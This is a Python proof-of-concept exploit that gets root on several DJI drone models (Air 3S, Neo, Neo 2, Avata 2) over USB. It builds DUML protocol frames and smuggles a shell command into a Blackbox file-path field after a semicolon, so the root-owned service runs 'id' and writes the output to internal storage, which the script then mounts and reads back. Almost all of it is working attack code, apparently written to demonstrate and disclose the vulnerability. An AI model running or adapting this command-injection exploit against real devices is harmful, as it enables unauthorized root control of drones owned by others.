#!/usr/bin/env python3
"""DJI Blackbox root proof. Requires PyUSB and a physical USB connection."""

import argparse
import re
import subprocess
import secrets
import time
from pathlib import Path

import usb.core
import usb.util


# name: (USB endpoint pairs, missing Blackbox path)
PROFILES = {
    "air3s": (((0x85, 0x04), (0x81, 0x01)), "/__air3s_no_mount__"),  # u:r:dji_blackbox:s0
    "neo": (((0x85, 0x04),), "/__wa521_no_mount__"),  # u:r:dji_services:s0
    "neo2": (((0x85, 0x04),), "/__wa020_no_mount__"),  # u:r:sel_services:s0
    "avata2": (((0x85, 0x04), (0x81, 0x01)), "/__wa520_no_mount__"),  # u:r:dji_services:s0
}


def crc8(data):
    value = 0x77
    for byte in data:
        value ^= byte
        for _ in range(8):
            value = (value >> 1) ^ (0x8C if value & 1 else 0)
    return value


def crc16(data):
    value = 0x3692
    for byte in data:
        value ^= byte
        for _ in range(8):
            value = (value >> 1) ^ (0x8408 if value & 1 else 0)
    return value


def duml(sender, target, seq, command, payload):
    size = 13 + len(payload)
    header = bytearray(b"\x55")
    header += ((1 << 10) | size).to_bytes(2, "little")
    header.append(crc8(header))
    header += bytes((sender[0] | sender[1] << 5, target[0] | target[1] << 5))
    header += seq.to_bytes(2, "little")
    header += bytes((0x40, *command))
    body = bytes(header) + payload
    return body + crc16(body).to_bytes(2, "little")


def replies(data):
    offset = 0
    while offset + 13 <= len(data):
        start = data.find(b"\x55", offset)
        if start < 0 or start + 13 > len(data):
            return
        size_field = int.from_bytes(data[start + 1:start + 3], "little")
        size = size_field & 0x3FF
        if size_field >> 10 != 1 or size < 13 or start + size > len(data):
            offset = start + 1
            continue
        frame = data[start:start + size]
        if crc8(frame[:3]) == frame[3] and crc16(frame[:-2]) == int.from_bytes(frame[-2:], "little"):
            yield ((frame[4] & 31, frame[4] >> 5),
                   (frame[5] & 31, frame[5] >> 5),
                   int.from_bytes(frame[6:8], "little"),
                   bool(frame[8] & 0x80),
                   (frame[9], frame[10]), frame[11:-2])
        offset = start + size


def choose_endpoints(candidates):
    devices = list(usb.core.find(find_all=True, idVendor=0x2CA3, idProduct=0x0020) or [])
    if len(devices) != 1:
        raise RuntimeError(f"expected one DJI USB device, found {len(devices)}")
    interface = devices[0].get_active_configuration()[(4, 0)]
    for in_address, out_address in candidates:
        in_ep = usb.util.find_descriptor(interface, bEndpointAddress=in_address)
        out_ep = usb.util.find_descriptor(interface, bEndpointAddress=out_address)
        if in_ep is not None and out_ep is not None:
            return in_address, out_address
    raise RuntimeError("profile USB endpoints are absent")


def send(endpoints, sender, target, seq, command, payload):
    devices = list(usb.core.find(find_all=True, idVendor=0x2CA3, idProduct=0x0020) or [])
    if len(devices) != 1:
        raise RuntimeError(f"expected one DJI USB device, found {len(devices)}")
    device = devices[0]
    interface = device.get_active_configuration()[(4, 0)]
    in_ep = usb.util.find_descriptor(interface, bEndpointAddress=endpoints[0])
    out_ep = usb.util.find_descriptor(interface, bEndpointAddress=endpoints[1])
    if in_ep is None or out_ep is None:
        raise RuntimeError("profile USB endpoints are absent")
    if device.is_kernel_driver_active(4):
        device.detach_kernel_driver(4)
    usb.util.claim_interface(device, 4)
    try:
        request = duml(sender, target, seq, command, payload)
        if out_ep.write(request, timeout=1000) != len(request):
            raise RuntimeError("short USB write")
        deadline = time.monotonic() + 30
        buffer = b""
        while time.monotonic() < deadline:
            try:
                buffer += bytes(in_ep.read(max(512, in_ep.wMaxPacketSize), timeout=100))
            except usb.core.USBTimeoutError:
                continue
            for source, destination, number, is_reply, seen_command, answer in replies(buffer):
                if (number == seq and is_reply and seen_command == command
                        and source == target and destination == sender):
                    return answer
            if len(buffer) > 4096:
                buffer = buffer[-1024:]
        raise RuntimeError(f"no reply to {command[0]:02x}:{command[1]:02x}; do not resend blindly")
    finally:
        usb.util.release_interface(device, 4)
        usb.util.dispose_resources(device)


def proof_volume():
    devices = list(usb.core.find(find_all=True, idVendor=0x2CA3, idProduct=0x0020) or [])
    if len(devices) != 1:
        raise RuntimeError("aircraft USB device changed during storage handoff")
    port = f"{devices[0].bus}-{'.'.join(map(str, devices[0].port_numbers))}"
    deadline = time.monotonic() + 30
    while time.monotonic() < deadline:
        for entry in Path("/sys/class/block").iterdir():
            if f"/{port}/" not in str(entry.resolve()):
                continue
            block = Path("/dev") / entry.name
            result = subprocess.run(["lsblk", "-ndo", "LABEL", str(block)],
                                    capture_output=True, text=True, check=True)
            if result.stdout.strip() == "InternalSto":
                return block
        time.sleep(0.2)
    raise RuntimeError("aircraft InternalSto volume did not appear")


def eject(block):
    lookup = subprocess.run([
        "gdbus", "call", "--system", "--dest", "org.freedesktop.UDisks2",
        "--object-path", f"/org/freedesktop/UDisks2/block_devices/{block.name}",
        "--method", "org.freedesktop.DBus.Properties.Get",
        "org.freedesktop.UDisks2.Block", "Drive",
    ], capture_output=True, text=True, check=True)
    match = re.fullmatch(r"\(<objectpath '(/org/freedesktop/UDisks2/drives/[A-Za-z0-9_]+)'>,\)\s*",
                         lookup.stdout)
    if match is None:
        raise RuntimeError("could not identify InternalSto's UDisks drive")
    subprocess.run([
        "gdbus", "call", "--system", "--dest", "org.freedesktop.UDisks2",
        "--object-path", match.group(1), "--method", "org.freedesktop.UDisks2.Drive.Eject",
        "{}",
    ], capture_output=True, text=True, check=True)


def capture_and_remove(name, block):
    subprocess.run(["udisksctl", "mount", "-b", str(block)], check=True,
                   capture_output=True, text=True)
    try:
        result = subprocess.run(["findmnt", "-rn", "-S", str(block), "-o", "TARGET"],
                                capture_output=True, text=True, check=True)
        mount = Path(result.stdout.strip())
        proof = mount / name
        data = proof.read_bytes().replace(b"\x00", b"")
        text = data.decode("utf-8", errors="replace")
        if "uid=0(root)" not in text:
            raise RuntimeError(f"proof did not show root: {text!r}")
        print(text, end="\n" if not text.endswith("\n") else "")
        proof.unlink()
        subprocess.run(["sync"], check=True)
    finally:
        subprocess.run(["udisksctl", "unmount", "-b", str(block)], check=True,
                       capture_output=True, text=True)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("profile", choices=PROFILES)
    args = parser.parse_args()
    profile = PROFILES[args.profile]
    endpoints = choose_endpoints(profile[0])
    name = "BC_" + secrets.token_hex(4).upper()
    path = (f"{profile[1]}; (id;cat /proc/self/attr/current) > "
            f"/mnt/media_rw/emulated/{name} 2>&1; sync; false").encode("ascii")
    payload = bytes((1, 2, 0, len(path))) + path + b"\x00"

    # 00:95 gives the aircraft the InternalSto volume for the Blackbox write.
    if send(endpoints, (10, 1), (8, 1), 0x9604, (0, 0x95), b"\x04") != b"\x00\x01":
        raise RuntimeError("InternalSto did not detach from the host")
    host_owned = False
    block = None
    try:
        # 19:31 runs the fixed proof in the root-owned Blackbox process.
        if send(endpoints, (10, 0), (29, 0), 0x9700, (0x19, 0x31), payload) != b"\xe8":
            raise RuntimeError("Blackbox did not return the expected error-path reply")
        # 00:95 gives the host the volume containing the output file.
        if send(endpoints, (10, 1), (8, 1), 0x9603, (0, 0x95), b"\x03") != b"\x00\x00":
            raise RuntimeError("InternalSto did not attach to the host")
        host_owned = True
        block = proof_volume()
        capture_and_remove(name, block)
    finally:
        # Once any host mount is gone, return InternalSto to the aircraft.
        if host_owned:
            if block is not None:
                mounted = subprocess.run(["findmnt", "-rn", "-S", str(block), "-o", "TARGET"],
                                         capture_output=True, text=True).returncode == 0
                if mounted:
                    raise RuntimeError("InternalSto is still mounted on the host")
                eject(block)
            reply = send(endpoints, (10, 1), (8, 1), 0x9604, (0, 0x95), b"\x04")
            if reply != b"\x00\x01":
                raise RuntimeError(f"InternalSto return replied {reply.hex()}")


if __name__ == "__main__":
    main()
